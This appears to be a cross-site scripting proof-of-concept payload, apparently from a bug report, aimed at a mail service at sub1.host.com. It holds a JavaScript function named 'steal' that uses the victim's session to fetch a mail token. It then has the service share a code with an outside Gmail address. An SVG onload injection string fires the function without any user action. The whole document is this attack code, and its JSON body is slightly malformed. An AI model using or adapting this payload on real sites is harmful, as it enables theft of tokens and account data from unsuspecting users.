<script>
function steal(){
var xmlH = new XMLHttpRequest();
xmlH.open("GET", "https://sub1.host.com/api/v4/mail-token", true);
xmlH.withCredentials = true;
xmlH.send();
xmlH.onload = function(){
data = JSON.parse(this.responseText);
var mail_token = data.mail_token;
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://sub1.host.com/api/v5/email/share-code", true);
xhr.setRequestHeader("MailToken", mail_token);
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send('{"target":"id:222920"},"recipient_emails":["inficalvin@gmail.com"],"message":"STOLEN WITHOUT NOTICE/Interaction + EMAIL OF VICTIM in TITLE"}');
}
}
</script>
[XSS]("><svg/onload=steal()>)